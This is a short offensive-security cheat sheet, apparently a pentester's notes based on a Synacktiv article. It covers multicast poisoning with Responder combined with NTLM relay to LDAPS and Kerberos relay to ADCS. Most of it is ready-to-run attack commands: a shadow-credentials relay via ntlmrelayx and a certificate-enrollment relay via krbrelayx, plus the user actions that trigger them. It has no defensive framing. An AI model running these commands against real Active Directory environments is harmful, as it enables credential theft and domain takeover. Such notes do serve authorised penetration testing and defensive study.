MANUAL: https://www.synacktiv.com/publications/taking-the-relaying-capabilities-of-multicast-poisoning-to-the-next-level-tricking.html

Tools:
* responder 
* impacket-smbserver
* ntlmrelayx.py
* krbrelayx

Requirements:
* Running a dir command targeting a non-existing SMB share in Windows cmd.
* Running the net use command targeting a non-existing SMB share in Windows cmd.
* Trying to access a non-existing SMB share from the file explorer interface.
* Trying to access a non-existing SMB share from a browser (such as Edge), or trying to load a non-existing SMB resource from a web page rendered by a browser.
* Searching for a non-existing SMB share in the "map network drive" browsing window.
* Searching for a non-existing SMB share from the "add network location" window.

NTLM relay to LDAPS
```bash
# 1. Start Responder with SMB OFF
sudo responder -I eth0 

#2. Prepare SMB server with !! username and password
sudo impacket-smbserver synacktiv . -smb2support -username somename -password anything 

#3. Start ntkmrelay to LDAPS
python3 ntlmrelayx.py -t ldaps://<dc-ip> --shadow-credentials --no-smb-server
```
Kerberos relay to ADCS
```bash
#1. On the attacker machine – Responder with LLMNR poisoner active and no HTTP/SMB servers
python3 Responder.py -I eth0 -N 'ad01-pki'

#2. On the attacker machine – SMB server with credentials
python3 examples/smbserver.py synacktiv . -smb2support -username anything -password anything

#3. # On the attacker machine – krbrelayx (no SMB server) targeting ADCS web enrollment endpoint
sudo python3 krbrelayx.py --target 'http://ad01-pki.corp.com/certsrv/' --adcs --template Machine
```

